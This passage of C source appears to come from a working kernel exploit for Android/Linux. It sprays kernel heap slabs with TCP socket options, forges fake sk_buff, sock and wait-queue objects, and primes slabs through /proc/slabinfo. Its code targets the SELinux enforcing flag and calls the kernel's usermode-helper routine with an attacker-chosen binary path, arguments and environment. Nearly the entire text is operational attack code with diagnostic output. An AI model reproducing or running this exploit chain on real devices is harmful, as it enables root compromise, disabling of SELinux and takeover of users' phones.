			args[k].start = SPRAY_TOTAL * k / nthreads;
			args[k].end = SPRAY_TOTAL * (k + 1U) / nthreads;
			args[k].cpu = (int)(k % 8U);
			created[k] = pthread_create(&tids[k], NULL,
						    spray_build_worker,
						    &args[k]) == 0;
			if (!created[k])
				spray_build_worker(&args[k]);
		}
		for (k = 0; k < nthreads; k++) {
			if (created[k])
				(void)pthread_join(tids[k], NULL);
			if (err == 0 && args[k].error != 0)
				err = args[k].error;
		}
	}
	if (err) {
		spray_active = 1;
		spray_teardown();
		return err;
	}
	spray_active = 1;
	spray_fds_live = true;
	fprintf(stderr, "SPRAY_PREPARED workers=%u\n", SPRAY_TOTAL);
	return 0;
}

static int spray_fire_cpu(unsigned int cpu_index)
{
	unsigned int i;
	int err;

	if (!spray_active || cpu_index >= FULL_RECLAIM_CPU_COUNT)
		return EINVAL;
	if (sched_getcpu() != spray_cpus[cpu_index]) {
		err = pin_current_thread(spray_cpus[cpu_index]);
		if (err != 0)
			return err;
	}
	for (i = 0; i < SPRAY_PER_CPU; i++) {
		unsigned int index = cpu_index * SPRAY_PER_CPU + i;
		int fd = spray_fds[index];

		if (fd < 0)
			return EINVAL;
		err = apply_txopt(fd, spray_ctl);
		if (err != 0) {
			fprintf(stderr,
				"SPRAY_OPT_FAIL cpu=%d index=%u errno=%d\n",
				spray_cpus[cpu_index], index, err);
			return err;
		}
	}
	return 0;
}

/* ------------------------------------- anonymous fake-object spray (layer 2)
 *
 * Anonymous fake-object spray (second layer).  The txopt slab spray
 * above allocates order-2 skbuff_fclone_cache slabs; if the stale fclone
 * slab page was released with migratetype MOVABLE or later split into
 * order-0 user pages, an anonymous page fault is the allocator that can
 * reclaim it.  Fill every 512-byte object slot of every 4 KiB page in a
 * private anonymous mapping with the same validated fake fclone object
 * (spray_ctl copied at txopt_size, so skb2/ref land on profile offsets).
 * ANON_FAKE_MB: default 128, 0 disables, capped at 512.
 */
static unsigned char *g_anon_fake_buf;
static size_t g_anon_fake_len;

static int anon_fake_spray(unsigned long *mb_out)
{
	const char *e = getenv("ANON_FAKE_MB");
	unsigned long mb = 128UL;
	unsigned char obj[512];
	size_t txopt_size = (size_t)g_prof.txopt_size;
	size_t len, off, slot;

	if (mb_out != NULL)
		*mb_out = 0;
	if (e != NULL && e[0] != '\0') {
		unsigned long v = strtoul(e, NULL, 0);

		if (v == 0)
			return 0;
		if (v <= 512UL)
			mb = v;
	}
	if (txopt_size == 0U || txopt_size + SPRAY_OPT_LEN > sizeof(obj))
		return EINVAL;
	len = (size_t)mb * 1024UL * 1024UL;
	if (g_anon_fake_buf != NULL && g_anon_fake_len != len) {
		(void)munmap(g_anon_fake_buf, g_anon_fake_len);
		g_anon_fake_buf = NULL;
		g_anon_fake_len = 0;
	}
	if (g_anon_fake_buf == NULL) {
		void *p = mmap(NULL, len, PROT_READ | PROT_WRITE,
			       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

		if (p == MAP_FAILED)
			return errno != 0 ? errno : ENOMEM;
		g_anon_fake_buf = p;
		g_anon_fake_len = len;
	} else {
		(void)madvise(g_anon_fake_buf, len, MADV_DONTNEED);
	}
	(void)madvise(g_anon_fake_buf, len, MADV_NOHUGEPAGE);
	memset(obj, 0, sizeof(obj));
	memcpy(obj + txopt_size, spray_ctl, SPRAY_OPT_LEN);
	for (off = 0; off < len; off += 4096U) {
		unsigned char *page = g_anon_fake_buf + off;

		for (slot = 0; slot < 4096U / sizeof(obj); slot++)
			memcpy(page + slot * sizeof(obj), obj, sizeof(obj));
	}
	if (mb_out != NULL)
		*mb_out = mb;
	return 0;
}

static void anon_fake_spray_release(void)
{
	if (g_anon_fake_buf != NULL && g_anon_fake_len != 0)
		(void)madvise(g_anon_fake_buf, g_anon_fake_len,
			      MADV_DONTNEED);
}

struct spray_parallel_arg {
	unsigned int cpu_index;
	int error;
};

/* Fire the whole 32768-object (1024 kmalloc-512 slab) fake spray on q_cpu.
 * The stale fclone slab page is freed on q_cpu by the reverse post-guard
 * drain; consuming every prepared socket on q_cpu removes the dependency
 * on which PCP sublist/buddy order the flushed page lands in.  The old
 * 8192-object (256-slab) q_cpu spray could miss the page when older
 * order-2 free pages sat ahead of it in buddy after the PCP drain. */
static int spray_fire_qcpu_range(unsigned int start, unsigned int end)
{
	unsigned int i;
	int err;

	if (!spray_active || start > end || end > SPRAY_TOTAL)
		return EINVAL;
	if (sched_getcpu() != spray_cpus[0]) {
		err = pin_current_thread(spray_cpus[0]);
		if (err != 0)
			return err;
	}
	for (i = start; i < end; i++) {
		int fd = spray_fds[i];

		if (fd < 0)
			return EINVAL;
		err = apply_txopt(fd, spray_ctl);
		if (err != 0) {
			fprintf(stderr,
				"SPRAY_OPT_FAIL cpu=%d index=%u errno=%d\n",
				spray_cpus[0], i, err);
			return err;
		}
	}
	return 0;
}

static int spray_fire_all_qcpu(void)
{
	return spray_fire_qcpu_range(0U, SPRAY_TOTAL);
}

#define SPRAY_PRE_THREADS 4U

struct spray_pre_arg {
	unsigned int start;
	unsigned int end;
	int cpu;
	int error;
	unsigned int applied;
};

static void *spray_pre_worker(void *opaque)
{
	struct spray_pre_arg *w = opaque;
	unsigned int i;

	if (w->cpu >= 0)
		(void)pin_current_thread(w->cpu);
	for (i = w->start; i < w->end; i++) {
		int fd = spray_fds[i];
		int err;

		if (fd < 0) {
			w->error = EINVAL;
			return NULL;
		}
		err = apply_txopt(fd, spray_ctl);
		if (err != 0) {
			fprintf(stderr,
				"SPRAY_PRE_OPT_FAIL cpu=%d index=%u errno=%d\n",
				w->cpu, i, err);
			w->error = err;
			return NULL;
		}
		w->applied++;
	}
	return NULL;
}

static void *spray_fire_parallel_worker(void *opaque)
{
	struct spray_parallel_arg *w = opaque;

	w->error = spray_fire_cpu(w->cpu_index);
	return NULL;
}

static int spray_fire_remaining_parallel(void)
{
	unsigned int n = FULL_RECLAIM_CPU_COUNT - 1U;
	pthread_t tids[FULL_RECLAIM_CPU_COUNT];
	struct spray_parallel_arg args[FULL_RECLAIM_CPU_COUNT];
	int created[FULL_RECLAIM_CPU_COUNT];
	unsigned int k;
	int first_error = 0;

	for (k = 0; k < n; k++) {
		memset(&args[k], 0, sizeof(args[k]));
		args[k].cpu_index = k + 1U;
		created[k] = pthread_create(&tids[k], NULL,
					    spray_fire_parallel_worker,
					    &args[k]) == 0;
		if (!created[k])
			spray_fire_parallel_worker(&args[k]);
	}
	for (k = 0; k < n; k++) {
		if (created[k])
			(void)pthread_join(tids[k], NULL);
		if (first_error == 0 && args[k].error != 0)
			first_error = args[k].error;
	}
	return first_error;
}

static int spray_fire(void)
{
	unsigned int cpu_index;
	int err;

	if (!spray_active)
		return EINVAL;
	for (cpu_index = 0; cpu_index < FULL_RECLAIM_CPU_COUNT; cpu_index++) {
		err = spray_fire_cpu(cpu_index);
		if (err != 0)
			return err;
	}
	fprintf(stderr, "SPRAY_FIRED workers=%u\n", SPRAY_TOTAL);
	return 0;
}

/* ----------------------------------------------------- fake skb/page build */

#define FAKE_WQ_OFF (honor_profile_runtime()->honor_fake_wq_off)
#define FAKE_WAIT_OFF (honor_profile_runtime()->honor_fake_wait_off)
#define FAKE_COMPL_OFF (honor_profile_runtime()->honor_fake_compl_off)
#define FAKE_PATH_OFF (honor_profile_runtime()->honor_fake_path_off)
#define FAKE_ARGV_OFF (honor_profile_runtime()->honor_fake_argv_off)
#define FAKE_ENVP_OFF (honor_profile_runtime()->honor_fake_envp_off)
#define FAKE_ENVSTR_OFF (honor_profile_runtime()->honor_fake_envstr_off)
#define FAKE_ARG1_OFF (honor_profile_runtime()->honor_fake_arg1_off)
#define FAKE_SOCK_OFF (honor_profile_runtime()->honor_fake_sock_off)
#define FAKE_ENVSTR        "PATH=/system/bin:/system/xbin:/vendor/bin:/sbin"

static int build_fake_ctl(uint64_t slide, int stage_kind, uint64_t P)
{
	unsigned char *fake;
	size_t txopt_size = (size_t)g_prof.txopt_size;
	size_t fake_off;
	size_t ref_off;
	uint64_t sk, destructor;

	if (txopt_size == 0U || g_prof.fclones_skb2_off < txopt_size ||
	    g_prof.fclones_ref_off < txopt_size)
		return EINVAL;
	fake_off = (size_t)g_prof.fclones_skb2_off - txopt_size;
	ref_off = (size_t)g_prof.fclones_ref_off - txopt_size;
	/* First 56 bytes hold the validated cmsg headers; the rest of the
	 * 448-byte option buffer is opaque to the kernel. */
	if (fake_off < 56U || fake_off + 240U > SPRAY_OPT_LEN ||
	    ref_off + 4U > SPRAY_OPT_LEN ||
	    ref_off < fake_off + 240U ||
	    g_prof.skb_users_off + 4U > 240U ||
	    g_prof.skb_head_off + 8U > 240U ||
	    g_prof.skb_nfct_off + 8U > 240U ||
	    g_prof.skb_refdst_off + 8U > 240U ||
	    g_prof.skb_destructor_off + 8U > 240U ||
	    g_prof.skb_sk_off + 8U > 240U)
		return EINVAL;
	build_txopt_cmsg(spray_ctl);
	fake = spray_ctl + fake_off;
	put_u64_le(fake, 0x00, 3); /* rb parent_color: root, black, parent 0 */
	put_u64_le(fake, 0x08, 0); /* rb_right */
	put_u64_le(fake, 0x10, 0); /* rb_left */
	if (stage_kind == 0) {
		uint64_t target = g_prof.sym_selinux_state + slide +
				  g_prof.selinux_enforcing_off;

		sk = target - g_prof.sk_rmem_alloc_off;
		destructor = g_prof.sym_sock_rmem_free + slide;
	} else {
		sk = P + FAKE_SOCK_OFF;
		destructor = g_prof.sym_sock_wfree + slide;
	}
	put_u64_le(fake, g_prof.skb_sk_off, sk);
	put_u64_le(fake, g_prof.skb_refdst_off, 0);
	put_u64_le(fake, g_prof.skb_destructor_off, destructor);
	put_u64_le(fake, g_prof.skb_nfct_off, 0);
	fake[g_prof.skb_fclone_byte_off] = 0x08; /* fclone = CLONE (2) */
	fake[g_prof.skb_active_extensions_off] = 0;
	put_u64_le(fake, g_prof.skb_head_off, 0);
	put_u32_le(fake, g_prof.skb_truesize_off, 1);
	put_u32_le(fake, g_prof.skb_users_off, 1);
	put_u32_le(spray_ctl, ref_off, 2);
	return 0;
}

static int build_controlled_page(unsigned char *page, uint64_t slide, uint64_t P,
				 const char *helper_path, const char *marker_path)
{
	size_t wait_func = FAKE_WAIT_OFF + g_prof.wait_func_off;
	size_t wait_entry = FAKE_WAIT_OFF + g_prof.wait_entry_off;
	size_t work = FAKE_WAIT_OFF + g_prof.poll_work_delta;
	size_t sched_byte = FAKE_WAIT_OFF - g_prof.poll_work_sched_back;
	size_t sock = FAKE_SOCK_OFF;
	const char *ug = getenv("UAR_UNLOAD_GUARD");
	const char *ug_norm = NULL;
	char env2[64] = "";
	size_t env1_sz = sizeof(FAKE_ENVSTR);
	size_t env2_sz = 0;

	if (strlen(helper_path) + 1 > FAKE_ARGV_OFF - FAKE_PATH_OFF)
		return ENAMETOOLONG;
	if (strlen(marker_path) + 1 > FAKE_SOCK_OFF - FAKE_ARG1_OFF)
		return ENAMETOOLONG;
	if (ug != NULL && ug[0] != 0) {
		if (strcmp(ug, "1") == 0 || strcmp(ug, "true") == 0 ||
		    strcmp(ug, "yes") == 0)
			ug_norm = "1";
		else if (strcmp(ug, "0") == 0 ||
			 strcmp(ug, "false") == 0 ||
			 strcmp(ug, "no") == 0)
			ug_norm = "0";
	}
	if (ug_norm != NULL) {
		env2_sz = (size_t)snprintf(env2, sizeof(env2),
					   "UAR_UNLOAD_GUARD=%s", ug_norm) + 1U;
		if (env2_sz > sizeof(env2))
			return EINVAL;
	}
	if (env1_sz + env2_sz > FAKE_ARG1_OFF - FAKE_ENVSTR_OFF)
		return EINVAL;
	if (work + g_prof.sub_wait_off + 8U > 4096U ||
	    FAKE_COMPL_OFF + g_prof.completion_task_list_off + 16U > 4096U ||
	    sock + g_prof.sk_write_space_off + 8U > 4096U)
		return EINVAL;
	memset(page, 0, 4096);
	/* socket_wq.wait.head -> entry list node at FAKE_WAIT_OFF+entry_off */
	put_u64_le(page, FAKE_WQ_OFF + g_prof.socket_wq_head_off,
		   P + wait_entry);
	put_u64_le(page, FAKE_WQ_OFF + g_prof.socket_wq_head_off + 8U,
		   P + wait_entry);
	/* wait_queue_entry */
	put_u64_le(page, wait_func, g_prof.sym_aio_poll_wake + slide);
	put_u64_le(page, wait_entry, P + FAKE_WQ_OFF +
		   g_prof.socket_wq_head_off);
	put_u64_le(page, wait_entry + 8U, P + FAKE_WQ_OFF +
		   g_prof.socket_wq_head_off);
	/* poll_iocb.work_scheduled = 0 (memset); subprocess_info at work */
	page[sched_byte] = 0;
	/* queue_work_on() on 6.18 requires the work list node to be
	 * initialized empty (next == prev == &entry); otherwise it WARNs
	 * and drops the work without linking it. */
	put_u64_le(page, work + 8U, P + work + 8U);
	put_u64_le(page, work + 16U, P + work + 8U);
	put_u64_le(page, work + g_prof.work_func_off,
		   g_prof.sym_call_usermodehelper_exec_work + slide);
	put_u64_le(page, work + g_prof.sub_complete_off, P + FAKE_COMPL_OFF);
	put_u64_le(page, work + g_prof.sub_path_off, P + FAKE_PATH_OFF);
	put_u64_le(page, work + g_prof.sub_argv_off, P + FAKE_ARGV_OFF);
	put_u64_le(page, work + g_prof.sub_envp_off, P + FAKE_ENVP_OFF);
	/* completion: done=0, lock=0, task_list self-loop */
	put_u64_le(page, FAKE_COMPL_OFF + g_prof.completion_task_list_off,
		   P + FAKE_COMPL_OFF + g_prof.completion_task_list_off);
	put_u64_le(page, FAKE_COMPL_OFF + g_prof.completion_task_list_off + 8U,
		   P + FAKE_COMPL_OFF + g_prof.completion_task_list_off);
	strcpy((char *)page + FAKE_PATH_OFF, helper_path);
	/* argv = {helper_path, marker_path, NULL} */
	put_u64_le(page, FAKE_ARGV_OFF, P + FAKE_PATH_OFF);
	put_u64_le(page, FAKE_ARGV_OFF + 8, P + FAKE_ARG1_OFF);
	put_u64_le(page, FAKE_ARGV_OFF + 16, 0);
	/* envp = { "PATH=...", ["UAR_UNLOAD_GUARD=0|1"], NULL } */
	put_u64_le(page, FAKE_ENVP_OFF, P + FAKE_ENVSTR_OFF);
	if (env2_sz != 0) {
		put_u64_le(page, FAKE_ENVP_OFF + 8,
			   P + FAKE_ENVSTR_OFF + env1_sz);
		put_u64_le(page, FAKE_ENVP_OFF + 16, 0);
	} else {
		put_u64_le(page, FAKE_ENVP_OFF + 8, 0);
	}
	strcpy((char *)page + FAKE_ENVSTR_OFF, FAKE_ENVSTR);
	if (env2_sz != 0)
		strcpy((char *)page + FAKE_ENVSTR_OFF + env1_sz, env2);
	strcpy((char *)page + FAKE_ARG1_OFF, marker_path);
	/* fake struct sock at P+FAKE_SOCK_OFF */
	put_u64_le(page, sock + g_prof.sk_flags_off, 0);
	put_u64_le(page, sock + g_prof.sk_wq_off, P + FAKE_WQ_OFF);
	put_u32_le(page, sock + g_prof.sk_wmem_alloc_off, 2);
	put_u64_le(page, sock + g_prof.sk_write_space_off,
		   g_prof.sym_sock_def_wakeup + slide);
	return 0;
}

/* --------------------------------------- optional external pre-purge check */
/* Diagnostic hook: when VERIFY_DIR is set, pause after the reclaim spray and
 * ask an external root-side verifier (kprobes on tracefs) whether the stale
 * out-of-order rb_node now holds our fake sk_buff.  A verified miss abandons
 * the victim without calling connect(AF_UNSPEC) (which would panic), so
 * reliability experiments can continue without rebooting.  With VERIFY_DIR
 * unset this is a no-op and the normal purge path runs unchanged. */
static int diag_seq;

static int diag_write_atomic(const char *path, const char *text)
{
	char tmp[PATH_MAX + 8];
	int fd;
	size_t len = strlen(text);
	ssize_t wr;

	snprintf(tmp, sizeof(tmp), "%s.tmp", path);
	fd = open(tmp, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0600);
	if (fd < 0)
		return -1;
	wr = write(fd, text, len);
	if (wr != (ssize_t)len) {
		close(fd);
		unlink(tmp);
		return -1;
	}
	(void)fsync(fd);
	close(fd);
	return rename(tmp, path);
}

static int diag_wait_file(const char *path, char *buf, size_t size,
			  int timeout_ms)
{
	uint64_t end = monotonic_ns() +
		(uint64_t)timeout_ms * UINT64_C(1000000);

	for (;;) {
		int fd = open(path, O_RDONLY | O_CLOEXEC);

		if (fd >= 0) {
			ssize_t n = read(fd, buf, size - 1);

			close(fd);
			if (n > 0) {
				buf[n] = 0;
				return 0;
			}
		}
		if (monotonic_ns() >= end)
			return -1;
		usleep(2000);
	}
}

static void pause_retain(const char *why);

static bool allow_unverified_purge(void)
{
	const char *e = getenv("ALLOW_UNVERIFIED_PURGE");

	return e != NULL && e[0] != '\0' && atoi(e) != 0;
}

/* /proc/slabinfo is readable in the shell/Shizuku domain (uid 2000) but
 * denied to untrusted_app.  SHELL_SLAB_GATE=1 enables the count-level
 * reclaim gate used when the exploit runs as shell without su. */
static bool shell_slab_gate_enabled(void)
{
	const char *e = getenv("SHELL_SLAB_GATE");

	return e != NULL && e[0] != '\0' && atoi(e) != 0;
}

static int slabinfo_read(const char *name, struct slabinfo_stat *out)
{
	FILE *f;
	char line[1024];
	size_t name_len = strlen(name);
	int rc = -1;

	if (out != NULL)
		memset(out, 0, sizeof(*out));
	if (getenv("UAR_NO_SLABINFO"))
		return -1;
	f = fopen("/proc/slabinfo", "r");
	if (f == NULL)
		return -1;
	while (fgets(line, sizeof(line), f) != NULL) {
		char *slabdata;
		unsigned long active, num, objsize, objperslab, pagesperslab;
		unsigned long active_slabs = 0, num_slabs = 0, shared = 0;

		if (strncmp(line, name, name_len) != 0 ||
		    line[name_len] != ' ')
			continue;
		if (sscanf(line + name_len + 1, "%lu %lu %lu %lu %lu",
			   &active, &num, &objsize, &objperslab,
			   &pagesperslab) != 5)
			continue;
		slabdata = strstr(line, "slabdata");
		if (slabdata != NULL)
			(void)sscanf(slabdata + 9, "%lu %lu %lu",
				     &active_slabs, &num_slabs, &shared);
		if (out != NULL) {
			out->active_objs = active;
			out->num_objs = num;
			out->objsize = objsize;
			out->objperslab = objperslab;
			out->pagesperslab = pagesperslab;
			out->slabs = num_slabs ? num_slabs : active_slabs;
		}
		rc = 0;
		break;
	}
	fclose(f);
	return rc;
}

/* Stage A fclone slab priming: allocate skbuff_fclone_cache objects one at
 * a time on @cpu (each 1-byte TCP send leaves a live receive-clone skb in a
 * held loopback pair) until slabinfo shows that a new slab was allocated.
 * The allocation that creates the slab leaves the CPU's active slab freshly
 * populated (~31 free objects), so the race's Q-lane allocations and any
 * background traffic cannot switch the CPU slab before close(q_fd); the
 * stale object then frees onto the per-CPU freelist and B's immediate send
 * reclaims it exactly.  Returns 1 on success, 0 if slabinfo is unavailable
 * or no slab boundary was observed, -1 on setup/pin failure. */
#define PRIME_SLAB_MAX_PAIRS 64U
#define PRIME_SLAB_MAX_ALLOCS 2048U
static int prime_slab_pairs[PRIME_SLAB_MAX_PAIRS][2];
static unsigned int prime_slab_pair_count;

static int prime_slab_open_pair(void)
{
	struct sockaddr_in local, client;
	socklen_t length = sizeof(local);
	int one = 1;
	int rcvbuf = 4 * 1024 * 1024;
	int sndbuf = 4 * 1024 * 1024;
	int mss = 256;
	int listener, tx, rx;

	if (prime_slab_pair_count >= PRIME_SLAB_MAX_PAIRS)
		return EMFILE;
	memset(&local, 0, sizeof(local));
	local.sin_family = AF_INET;
	local.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	listener = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (listener < 0)
		return errno;
	if (setsockopt(listener, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0 ||
	    bind(listener, (struct sockaddr *)&local, sizeof(local)) != 0 ||
	    listen(listener, 4) != 0 ||
	    getsockname(listener, (struct sockaddr *)&local, &length) != 0) {
		int err = errno;

		close(listener);
		return err;
	}
	memset(&client, 0, sizeof(client));
	client.sin_family = AF_INET;
	client.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	client.sin_port = local.sin_port;
	tx = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (tx < 0) {
		int err = errno;

		close(listener);
		return err;
	}
	(void)setsockopt(tx, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
	if (setsockopt(tx, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0 ||
	    setsockopt(tx, IPPROTO_TCP, TCP_MAXSEG, &mss, sizeof(mss)) != 0 ||
	    connect(tx, (struct sockaddr *)&client, sizeof(client)) != 0) {
		int err = errno;

		close(tx);
		close(listener);
		return err;
	}
	rx = accept4(listener, NULL, NULL, SOCK_CLOEXEC);
	if (rx < 0) {
		int err = errno;

		close(tx);
		close(listener);
		return err;
	}
	(void)setsockopt(rx, SOL_SOCKET, SO_RCVBUF, &rcvbuf, sizeof(rcvbuf));
	(void)setsockopt(rx, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));
	close(listener);
	prime_slab_pairs[prime_slab_pair_count][0] = tx;
	prime_slab_pairs[prime_slab_pair_count][1] = rx;
	prime_slab_pair_count++;
	return 0;
}

static int full_prime_fclone_slab(int cpu)
{
	struct slabinfo_stat before, after;
	const char *e = getenv("PRIME_SLAB");
	unsigned int i;

	if (e != NULL && e[0] != '\0' && atoi(e) == 0)
		return 0;
	if (pin_current_thread(cpu) != 0)
		return -1;
	if (slabinfo_read("skbuff_fclone_cache", &before) != 0)
		return 0;
	if (prime_slab_pair_count == 0 && prime_slab_open_pair() != 0)
		return 0;
	for (i = 0; i < PRIME_SLAB_MAX_ALLOCS; i++) {
		unsigned char payload[512];
		int pair = (int)prime_slab_pair_count - 1;
		int err;

		memset(payload, (int)(i & 0xffU), sizeof(payload));
		err = send_once(prime_slab_pairs[pair][0], payload,
				sizeof(payload));
		if (err != 0) {
			if (prime_slab_open_pair() != 0)
				break;
			if (slabinfo_read("skbuff_fclone_cache", &before) != 0)
				break;
			continue;
		}
		if (slabinfo_read("skbuff_fclone_cache", &after) != 0)
			break;
		if (after.slabs > before.slabs ||
		    after.num_objs > before.num_objs) {
			fprintf(stderr,
				"PRIME_SLAB ok cpu=%d allocs=%u slabs=%lu->%lu objs=%lu->%lu active=%lu->%lu pairs=%u\n",
				cpu, i + 1U, before.slabs, after.slabs,
				before.num_objs, after.num_objs,
				before.active_objs, after.active_objs,
				prime_slab_pair_count);
			return 1;
		}
		before = after;
	}
	fprintf(stderr,
		"PRIME_SLAB miss cpu=%d allocs=%u slabs=%lu objs=%lu active=%lu pairs=%u\n",
		cpu, i, before.slabs, before.num_objs, before.active_objs,
		prime_slab_pair_count);
	return 0;
}

static void prime_slab_release(void)
{
	unsigned int i;

	for (i = 0; i < prime_slab_pair_count; i++) {
		if (prime_slab_pairs[i][0] >= 0)
			(void)close(prime_slab_pairs[i][0]);
		if (prime_slab_pairs[i][1] >= 0)
			(void)close(prime_slab_pairs[i][1]);
		prime_slab_pairs[i][0] = -1;
		prime_slab_pairs[i][1] = -1;
	}
	prime_slab_pair_count = 0;
}

/* Stage B/C populates this from slabinfo after reclaim and before purge:
 * 1 = count gate passed, 0 = miss, -1 = not evaluated. */
static int g_slab_gate_verdict = -1;

static int diag_prepurge(int victim_fd, int stage_kind, unsigned int slot,
			 unsigned int attempt)
{
	const char *dir = getenv("VERIFY_DIR");
	char path[PATH_MAX], msg[256], buf[512];
	int seq;

	/* An unverified purge of a hazardous victim can panic in
	 * rb_next()/skb_rbtree_purge() when the reclaim missed.  Refuse it
	 * unless the operator explicitly opted into the panic risk. */
	if (!dir || !dir[0]) {
		/* Deterministic reclaim + B-decoy safety mode: the purge is
		 * safe by construction (the stale slot is either the fake
		 * kmalloc-512 skb or a live single-node OOO decoy skb), so
		 * no external address-level oracle is required.  The slabinfo
		 * count verdict is diagnostic unless STRICT_SLAB_GATE=1. */
		if (shell_slab_gate_enabled()) {
			const char *strict = getenv("STRICT_SLAB_GATE");
			bool strict_gate = strict != NULL && strict[0] != '\0' &&
				atoi(strict) != 0;

			if (stage_kind == 2) {
				fprintf(stderr,
					"SLABGATE_STAGEA_SKIP slot=%u attempt=%u (no address-level oracle)\n",
					slot, attempt);
				return 1;
			}
			fprintf(stderr,
				"SLABGATE_RESULT slot=%u attempt=%u stage=%d verdict=%s%s\n",
				slot, attempt, stage_kind,
				g_slab_gate_verdict == 1 ? "OK" : "MISS",
				strict_gate ? "" : " (diagnostic)");
			if (strict_gate)
				return g_slab_gate_verdict == 1 ? 1 : 0;
			return 1;
		}
		if (getenv("REQUIRE_VERIFY") != NULL &&
		    atoi(getenv("REQUIRE_VERIFY")) != 0)
			return 2;
		return 1;
	}
	seq = ++diag_seq;
	{
		static const char *const companions[] = {
			"armed_sk", "sk_done", "armed_rd1", "rd1_done",
			"armed_rd2", "rd2_done", "verdict"
		};
		unsigned int ci;

		for (ci = 0; ci < sizeof(companions) / sizeof(companions[0]);
		     ci++) {
			snprintf(path, sizeof(path), "%s/%s.%d", dir,
				 companions[ci], seq);
			(void)unlink(path);
		}
	}
	snprintf(path, sizeof(path), "%s/request.%d", dir, seq);
	snprintf(msg, sizeof(msg), "pid=%d stage=%d slot=%u attempt=%u\n",
		 (int)getpid(), stage_kind, slot, attempt);
	if (diag_write_atomic(path, msg) != 0) {
		fprintf(stderr, "VERIFY_ERR write request errno=%d\n", errno);
		return -2;
	}
	snprintf(path, sizeof(path), "%s/armed_sk.%d", dir, seq);
	if (diag_wait_file(path, buf, sizeof(buf), 8000) != 0) {
		fprintf(stderr, "VERIFY_ERR timeout armed_sk seq=%d\n", seq);
		return -2;
	}
	{
		struct tcp_info info;
		socklen_t len = sizeof(info);

		memset(&info, 0, sizeof(info));
		(void)getsockopt(victim_fd, IPPROTO_TCP, TCP_INFO, &info, &len);
	}
	snprintf(path, sizeof(path), "%s/sk_done.%d", dir, seq);
	(void)diag_write_atomic(path, "1\n");
	snprintf(path, sizeof(path), "%s/armed_rd1.%d", dir, seq);
	if (diag_wait_file(path, buf, sizeof(buf), 8000) != 0) {
		fprintf(stderr, "VERIFY_ERR timeout armed_rd1 seq=%d\n", seq);
		return -2;
	}
	(void)syscall(SYS_getpid);
	snprintf(path, sizeof(path), "%s/rd1_done.%d", dir, seq);
	(void)diag_write_atomic(path, "1\n");
	snprintf(path, sizeof(path), "%s/armed_rd2.%d", dir, seq);
	if (diag_wait_file(path, buf, sizeof(buf), 8000) != 0) {
		fprintf(stderr, "VERIFY_ERR timeout armed_rd2 seq=%d\n", seq);
		return -2;
	}
	(void)syscall(SYS_getpid);
	snprintf(path, sizeof(path), "%s/rd2_done.%d", dir, seq);
	(void)diag_write_atomic(path, "1\n");
	snprintf(path, sizeof(path), "%s/verdict.%d", dir, seq);
	if (diag_wait_file(path, buf, sizeof(buf), 8000) != 0) {
		fprintf(stderr, "VERIFY_ERR timeout verdict seq=%d\n", seq);
		return -2;
	}
	fprintf(stderr, "VERIFY_RESULT seq=%d stage=%d slot=%u attempt=%u %s",
		seq, stage_kind, slot, attempt, buf);
	if (buf[0] == 'O' && buf[1] == 'K') {
		if (getenv("VERIFY_DRY"))
			return 0;
		return 1;
	}
	if (strncmp(buf, "ERR", 3) == 0)
		return -2;
	return 0;
}

static void close_stage_guards(struct full_exploit_stage *stage)
{
	unsigned int i;

	if (stage->guards != NULL) {
		for (i = 0; i < FULL_GUARD_COUNT; i++) {
			if (stage->guards[i].tx >= 0)
				(void)close(stage->guards[i].tx);
			if (stage->guards[i].rx >= 0)
				(void)close(stage->guards[i].rx);
			stage->guards[i].tx = -1;
			stage->guards[i].rx = -1;
		}
		free(stage->guards);
		stage->guards = NULL;
	}
	stage->pairs_made = 0;
	if (stage->listener >= 0) {
		(void)close(stage->listener);
		stage->listener = -1;
	}
}

static void diag_abandon_after_spray_miss(struct full_exploit_stage *stage)
{
	close_stage_guards(stage);
	/* victim_fd (and the held sockets inside result) stay open: closing a
	 * morphed victim with a dangling OOO tree would purge and panic. */
	stage->race.victim_fd = -1;
}

/* --------------------------------------------------- one cmsg-skb trigger */

/* The race function tries several attempts internally.  Failed morphed
 * attempts retain their victim/Q/old sockets, and those sockets keep live
 * skbs in skbuff_fclone_cache slabs.  If the flush guards are armed only
 * once before the whole attempt loop, the successful attempt's stale skb
 * shares its slab with those retained skbs, so the slab can never become
 * empty and be reused by kmalloc-512.  Re-drain and re-arm the flush guards
 * on q_cpu at the start of every attempt (via the sender-lane prefill hook,
 * which runs in the q_lane thread already pinned to q_cpu) so the race's
 * allocations always start from a fresh slab containing only our guards. */
static struct full_exploit_stage *g_flush_stage;
static int g_flush_qcpu;
static struct full_socket_pair *g_flush_pool;
static unsigned int g_flush_pool_count;
static unsigned int g_flush_wanted = FULL_FLUSH_GUARD_COUNT;

#define FLUSH_POOL_CAP 16384U

static void raise_flush_pool_to(unsigned int want)
{
	if (want > FLUSH_POOL_CAP)
		want = FLUSH_POOL_CAP;
	if (want > g_flush_wanted) {
		g_flush_wanted = want;
		fprintf(stderr, "FLUSH_POOL_RAISE wanted=%u\n",
			g_flush_wanted);
	}
}

/* When a Stage B/C root misses the kmalloc-512 spray, the target fclone
 * slab still contains live OOO skbs (often from retained sockets in the
 * global skbuff_fclone_cache partial lists).  Grow the clean-fill guard
 * pool on the next slot so the race is pushed past all partial slabs into
 * a fresh slab. */
static void bump_flush_pool(void)
{
	unsigned int next = g_flush_wanted * 2U;

	if (next > FLUSH_POOL_CAP)
		next = FLUSH_POOL_CAP;
	if (next != g_flush_wanted) {
		g_flush_wanted = next;
		fprintf(stderr, "FLUSH_POOL_BUMP wanted=%u\n", g_flush_wanted);
	}
}
#define FLUSH_POOL_CHUNK 8192U

static int ensure_flush_pool(unsigned int wanted)
{
	struct full_socket_pair *grown;
	unsigned int i;
	int one = 1;

	if (g_flush_pool_count >= wanted)
		return 0;
	grown = realloc(g_flush_pool, wanted * sizeof(*grown));
	if (grown == NULL)
		return ENOMEM;
	g_flush_pool = grown;
	for (i = g_flush_pool_count; i < wanted; i++) {
